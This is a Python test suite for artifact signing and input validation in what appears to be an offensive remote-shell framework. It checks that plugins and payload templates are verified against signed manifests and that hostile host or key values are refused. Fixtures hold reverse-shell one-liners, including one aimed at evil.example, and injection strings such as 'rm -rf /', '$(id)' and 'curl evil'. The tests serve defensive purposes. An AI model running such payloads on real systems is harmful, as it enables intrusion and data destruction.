"""Artifact signing: plugin and payload integrity gates.

``plugins/`` is an auto-discovery directory, so any file dropped there used to
be imported with the operator's privileges. The registry now verifies a digest
(and an Ed25519 signature when the manifest carries one) before importing.
"""

import json
import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from core import integrity as core_integrity
from core.integrity import (
    IntegrityError, VerificationResult, build_manifest, generate_keypair,
    load_manifest, load_private_key, load_public_key, sign_message,
    verify_directory, verify_file, verify_message,
)

PLUGIN_SOURCE = '''
from core.plugin import NexPlugin


class Demo({base}):
    name = "demo"
    description = "test plugin"
    platform = "all"
    category = "custom"

    def run(self, session, args):
        return "ran"
'''


class IntegrityPrimitiveTests(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)
        self.private = self.root / 'keys' / 'integrity.key'
        self.public = self.root / 'keys' / 'integrity.pub'

    def _keypair(self):
        return generate_keypair(self.private, self.public)

    @unittest.skipUnless(core_integrity.HAS_CRYPTOGRAPHY, "cryptography missing")
    def test_keypair_roundtrip_and_no_clobber(self):
        private_path, public_path = self._keypair()
        self.assertTrue(private_path.exists())
        self.assertTrue(public_path.exists())

        key = load_private_key(private_path)
        pub = load_public_key(public_path)
        signature = sign_message(key, 'hello')
        self.assertTrue(verify_message(pub, 'hello', signature))
        self.assertFalse(verify_message(pub, 'hello!', signature))

        with self.assertRaises(IntegrityError):
            generate_keypair(private_path, public_path)

        # The private key must not be world readable.
        if os.name != 'nt':
            self.assertEqual(private_path.stat().st_mode & 0o777, 0o600)

    @unittest.skipUnless(core_integrity.HAS_CRYPTOGRAPHY, "cryptography missing")
    def test_signature_from_another_key_is_rejected(self):
        self._keypair()
        other_private = self.root / 'other.key'
        other_public = self.root / 'other.pub'
        generate_keypair(other_private, other_public)

        signature = sign_message(load_private_key(other_private), 'payload')
        self.assertFalse(
            verify_message(load_public_key(self.public), 'payload', signature)
        )

    def test_missing_key_produces_actionable_error(self):
        with self.assertRaises(IntegrityError) as ctx:
            load_private_key(self.root / 'absent.key')
        self.assertIn('core.integrity init', str(ctx.exception))

    def test_mode_resolution(self):
        self.assertEqual(core_integrity.resolve_mode('off'), 'off')
        self.assertEqual(core_integrity.resolve_mode('ENFORCE'), 'enforce')
        self.assertEqual(
            core_integrity.resolve_mode(None, env_var='NEXSHELL_UNSET_VAR_XYZ'),
            core_integrity.DEFAULT_MODE,
        )
        with mock.patch.dict(os.environ, {'NEXSHELL_TEST_MODE': 'enforce'}):
            self.assertEqual(
                core_integrity.resolve_mode(None, env_var='NEXSHELL_TEST_MODE'),
                'enforce',
            )
        # Unknown values degrade to the documented default instead of failing.
        self.assertEqual(core_integrity.resolve_mode('banana'), 'warn')

    # ── manifests ────────────────────────────────────────────────────────────

    def _write(self, name: str, body: str) -> Path:
        path = self.root / name
        path.write_text(body, encoding='utf-8')
        return path

    def test_digest_manifest_detects_edits(self):
        self._write('a.py', 'print(1)\n')
        manifest = build_manifest(self.root, ('*.py',))
        self.assertIn('a.py', manifest['files'])

        self.assertTrue(verify_file(self.root / 'a.py', manifest).trusted)

        self._write('a.py', 'print(2)\n')
        result = verify_file(self.root / 'a.py', manifest)
        self.assertEqual(result.status, VerificationResult.MISMATCH)

    def test_signed_manifest_binds_name_and_digest(self):
        self._keypair()
        key = load_private_key(self.private)
        self._write('a.py', 'print(1)\n')
        manifest = build_manifest(self.root, ('*.py',), key)
        self.assertEqual(manifest['signature'], 'ed25519')
        self.assertIn('signature', manifest['files']['a.py'])

        self.assertTrue(
            verify_file(self.root / 'a.py', manifest,
                        load_public_key(self.public)).trusted
        )

        # Copying a signed entry to another filename must not verify.
        (self.root / 'b.py').write_text('print(1)\n', encoding='utf-8')
        manifest['files']['b.py'] = dict(manifest['files']['a.py'])
        result = verify_file(self.root / 'b.py', manifest,
                             load_public_key(self.public))
        self.assertEqual(result.status, VerificationResult.BAD_SIGNATURE)

    def test_unsigned_file_in_signed_manifest(self):
        self._keypair()
        key = load_private_key(self.private)
        self._write('a.py', 'print(1)\n')
        manifest = build_manifest(self.root, ('*.py',), key)
        self._write('new.py', 'print(3)\n')
        result = verify_file(self.root / 'new.py', manifest,
                             load_public_key(self.public))
        self.assertEqual(result.status, VerificationResult.UNSIGNED)

    def test_manifest_roundtrip_and_validation(self):
        self._write('a.py', 'print(1)\n')
        manifest = build_manifest(self.root, ('*.py',))
        path = core_integrity.write_manifest(self.root, manifest, 'MANIFEST.json')
        self.assertTrue(path.exists())
        self.assertEqual(load_manifest(self.root, 'MANIFEST.json')['version'],
                         core_integrity.MANIFEST_VERSION)

        (self.root / 'bad.json').write_text('{"version": 99, "files": {}}',
                                            encoding='utf-8')
        with self.assertRaises(IntegrityError):
            load_manifest(self.root, 'bad.json')

        (self.root / 'junk.json').write_text('not json', encoding='utf-8')
        with self.assertRaises(IntegrityError):
            load_manifest(self.root, 'junk.json')

    def test_recursive_manifest_uses_relative_paths(self):
        nested = self.root / 'linux'
        nested.mkdir()
        (nested / 'a.sh').write_text('echo hi\n', encoding='utf-8')
        (self.root / 'top.sh').write_text('echo top\n', encoding='utf-8')

        manifest = build_manifest(self.root, ('*.sh',), recursive=True)
        self.assertEqual(sorted(manifest['files']), ['linux/a.sh', 'top.sh'])

        results = verify_directory(self.root, ('*.sh',), manifest=manifest,
                                   recursive=True)
        self.assertEqual({r.status for r in results}, {VerificationResult.OK})


class PluginRegistryIntegrityTests(unittest.TestCase):
    """The registry must refuse untrusted plugin code when enforcing."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)
        self.plugins = self.root / 'plugins'
        self.plugins.mkdir()
        self.keydir = self.root / 'keys'
        self.private = self.keydir / 'integrity.key'
        self.public = self.keydir / 'integrity.pub'

        self._patch = mock.patch.multiple(
            core_integrity,
            PRIVATE_KEY_PATH=self.private,
            PUBLIC_KEY_PATH=self.public,
        )
        self._patch.start()
        self.addCleanup(self._patch.stop)

    def _plugin(self, name='demo.py', body=None):
        path = self.plugins / name
        path.write_text(body or PLUGIN_SOURCE.format(base='NexPlugin'),
                        encoding='utf-8')
        return path

    def _registry(self, mode):
        from core.plugin import PluginRegistry
        return PluginRegistry(plugin_dir=str(self.plugins), integrity=mode)

    def test_warn_mode_loads_unsigned_plugins(self):
        self._plugin()
        registry = self._registry('warn')
        self.assertEqual(registry.discover(), ['demo'])
        report = registry.integrity_report()
        self.assertEqual(report[0]['status'], 'unsigned')

    def test_enforce_without_manifest_refuses_everything(self):
        self._plugin()
        registry = self._registry('enforce')
        self.assertEqual(registry.discover(), [])
        self.assertEqual(len(registry), 0)

    def test_enforce_accepts_a_matching_manifest(self):
        self._plugin()
        manifest = core_integrity.build_manifest(self.plugins, ('*.py',))
        core_integrity.write_manifest(self.plugins, manifest)

        registry = self._registry('enforce')
        self.assertEqual(registry.discover(), ['demo'])
        self.assertEqual(registry.integrity_report()[0]['status'], 'ok')

    def test_enforce_refuses_tampered_plugin(self):
        path = self._plugin()
        manifest = core_integrity.build_manifest(self.plugins, ('*.py',))
        core_integrity.write_manifest(self.plugins, manifest)

        path.write_text(
            PLUGIN_SOURCE.format(base='NexPlugin') + '\n# injected\n',
            encoding='utf-8',
        )
        registry = self._registry('enforce')
        self.assertEqual(registry.discover(), [])
        self.assertEqual(registry.integrity_report()[0]['status'], 'mismatch')

    def test_warn_mode_loads_tampered_plugin_but_reports_it(self):
        path = self._plugin()
        manifest = core_integrity.build_manifest(self.plugins, ('*.py',))
        core_integrity.write_manifest(self.plugins, manifest)
        path.write_text(PLUGIN_SOURCE.format(base='NexPlugin') + '\n# injected\n',
                        encoding='utf-8')

        registry = self._registry('warn')
        self.assertEqual(registry.discover(), ['demo'])
        self.assertEqual(registry.integrity_report()[0]['status'], 'mismatch')

    def test_off_mode_skips_verification(self):
        self._plugin()
        registry = self._registry('off')
        self.assertEqual(registry.discover(), ['demo'])
        self.assertEqual(registry.integrity_report()[0]['status'], 'skipped')

    @unittest.skipUnless(core_integrity.HAS_CRYPTOGRAPHY, "cryptography missing")
    def test_signed_manifest_verifies_through_the_registry(self):
        generate_keypair(self.private, self.public)
        self._plugin()
        manifest = core_integrity.build_manifest(
            self.plugins, ('*.py',), load_private_key(self.private)
        )
        core_integrity.write_manifest(self.plugins, manifest)

        registry = self._registry('enforce')
        self.assertEqual(registry.discover(), ['demo'])
        self.assertEqual(registry.integrity_report()[0]['status'], 'ok')

    @unittest.skipUnless(core_integrity.HAS_CRYPTOGRAPHY, "cryptography missing")
    def test_plugin_signed_by_a_different_key_is_refused(self):
        generate_keypair(self.private, self.public)
        other_private = self.root / 'other.key'
        generate_keypair(other_private, self.root / 'other.pub')

        self._plugin()
        manifest = core_integrity.build_manifest(
            self.plugins, ('*.py',), load_private_key(other_private)
        )
        core_integrity.write_manifest(self.plugins, manifest)

        registry = self._registry('enforce')
        self.assertEqual(registry.discover(), [])
        self.assertEqual(registry.integrity_report()[0]['status'], 'bad-signature')


class PayloadTemplateIntegrityTests(unittest.TestCase):
    def setUp(self):
        import payloads
        self.payloads = payloads
        self.library = payloads.PayloadLibrary
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)
        (self.root / 'linux').mkdir()
        template = self.root / 'linux' / 'demo.sh'
        template.write_text('bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1\n',
                            encoding='utf-8')
        self.template = template

        # Register the restore first: a failing setUp must not leave the
        # module pointing at a temp directory that is about to disappear.
        self._saved_dir = payloads.PAYLOAD_DIR
        self.addCleanup(self._restore)

        payloads.PAYLOAD_DIR = self.root
        self.library.TEMPLATES['__test__'] = str(template)

    def _restore(self):
        self.payloads.PAYLOAD_DIR = self._saved_dir
        self.library.TEMPLATES.pop('__test__', None)
        for var in ('NEXSHELL_PAYLOAD_INTEGRITY', 'NEXSHELL_ATREST'):
            os.environ.pop(var, None)

    def _write_manifest(self):
        manifest = core_integrity.build_manifest(
            self.root, ('*.sh',), recursive=True
        )
        core_integrity.write_manifest(self.root, manifest,
                                      self.payloads.MANIFEST_FILE)

    def test_verify_reports_shipped_style_templates(self):
        self._write_manifest()
        report = self.library.verify()
        self.assertEqual(len(report), 1)
        self.assertEqual(report[0]['status'], 'ok')

    def test_render_succeeds_with_matching_manifest(self):
        self._write_manifest()
        with mock.patch.dict(os.environ,
                             {'NEXSHELL_PAYLOAD_INTEGRITY': 'enforce'}):
            rendered = self.payloads.PayloadLibrary.render(
                '__test__', '10.0.0.1', 4444
            )
        self.assertIn('10.0.0.1', rendered)

    def test_enforce_blocks_a_tampered_template(self):
        self._write_manifest()
        self.template.write_text(
            'bash -i >& /dev/tcp/evil.example/443 0>&1\n', encoding='utf-8'
        )
        with mock.patch.dict(os.environ,
                             {'NEXSHELL_PAYLOAD_INTEGRITY': 'enforce'}):
            self.assertIsNone(
                self.payloads.PayloadLibrary.render('__test__', '10.0.0.1', 4444)
            )

    def test_warn_mode_renders_tampered_template(self):
        self._write_manifest()
        self.template.write_text('changed\n', encoding='utf-8')
        with mock.patch.dict(os.environ,
                             {'NEXSHELL_PAYLOAD_INTEGRITY': 'warn'}):
            self.assertIsNotNone(
                self.payloads.PayloadLibrary.render('__test__', '10.0.0.1', 4444)
            )

    def test_enforce_without_manifest_blocks_rendering(self):
        with mock.patch.dict(os.environ,
                             {'NEXSHELL_PAYLOAD_INTEGRITY': 'enforce'}):
            self.assertIsNone(
                self.payloads.PayloadLibrary.render('__test__', '10.0.0.1', 4444)
            )


class PayloadInputValidationTests(unittest.TestCase):
    """Operator-supplied values are interpolated into generated code."""

    def setUp(self):
        import payloads
        self.library = payloads.PayloadLibrary
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)
        template = self.root / 'demo.sh'
        template.write_text('nc {LHOST} {LPORT}\n', encoding='utf-8')

        self._saved_dir = payloads.PAYLOAD_DIR
        self.addCleanup(self._restore)

        payloads.PAYLOAD_DIR = self.root
        self.library.TEMPLATES['__input__'] = str(template)
        with mock.patch.dict(os.environ,
                             {'NEXSHELL_PAYLOAD_INTEGRITY': 'off'}):
            pass

    def _restore(self):
        import payloads
        payloads.PAYLOAD_DIR = self._saved_dir
        self.library.TEMPLATES.pop('__input__', None)
        os.environ.pop('NEXSHELL_PAYLOAD_INTEGRITY', None)

    def test_valid_targets_render(self):
        with mock.patch.dict(os.environ, {'NEXSHELL_PAYLOAD_INTEGRITY': 'off'}):
            rendered = self.library.render('__input__', '10.10.14.5', 4444)
        self.assertEqual(rendered.strip(), 'nc 10.10.14.5 4444')

    def test_hostile_lhost_is_refused(self):
        hostile = (
            "10.0.0.1'; rm -rf / #",
            '10.0.0.1$(id)',
            '10.0.0.1`whoami`',
            '10.0.0.1 && curl evil',
            '',
            '   ',
            'a' * 300,
        )
        with mock.patch.dict(os.environ, {'NEXSHELL_PAYLOAD_INTEGRITY': 'off'}):
            for value in hostile:
                self.assertIsNone(
                    self.library.render('__input__', value, 4444),
                    f"accepted hostile LHOST: {value!r}",
                )

    def test_bad_ports_are_refused(self):
        with mock.patch.dict(os.environ, {'NEXSHELL_PAYLOAD_INTEGRITY': 'off'}):
            for value in (0, -1, 65536, 'abc', None):
                self.assertIsNone(
                    self.library.render('__input__', '10.0.0.1', value),
                    f"accepted invalid port: {value!r}",
                )


class AgentKeyValidationTests(unittest.TestCase):
    """The obfuscation key is embedded in generated agent source."""

    def test_safe_keys_are_accepted(self):
        from modules.transport.http_tunnel import _validate_agent_key
        for value in ('deadBEEF', 'a-b_c.d', 'a+/==', ''):
            self.assertEqual(_validate_agent_key(value), value)

    def test_injection_attempts_are_rejected(self):
        from modules.transport.http_tunnel import _validate_agent_key
        for value in ("k'; rm -rf / #", 'a b', 'a;b', 'a`id`', 'a$(id)',
                      'a"b', "a'b", 'x' * 200):
            with self.assertRaises(ValueError):
                _validate_agent_key(value)

    def test_generate_agent_embeds_a_validated_key(self):
        from modules.transport.http_tunnel import generate_http_agent
        agent = generate_http_agent('10.0.0.1', 8080, '/api/ping', 5, 0,
                                    xor_key='abc123')
        self.assertIn("k=b'abc123'", agent)
        with self.assertRaises(ValueError):
            generate_http_agent('10.0.0.1', 8080, '/api/ping', 5, 0,
                                xor_key="'; id; '")


class ShippedArtifactsTests(unittest.TestCase):
    """The manifests committed with the repo must match what is on disk."""

    def test_shipped_payload_manifest_matches(self):
        import payloads
        report = payloads.PayloadLibrary.verify()
        self.assertGreater(len(report), 20)
        bad = [row for row in report if row['status'] not in ('ok',)]
        self.assertEqual(bad, [], f"payload templates drifted: {bad}")

    def test_shipped_plugin_manifest_matches(self):
        from core.plugin import PluginRegistry
        registry = PluginRegistry(integrity='warn')
        registry.discover()
        bad = [row for row in registry.integrity_report()
               if row['status'] not in ('ok', 'skipped')]
        self.assertEqual(bad, [], f"plugin files drifted: {bad}")


if __name__ == '__main__':
    unittest.main()
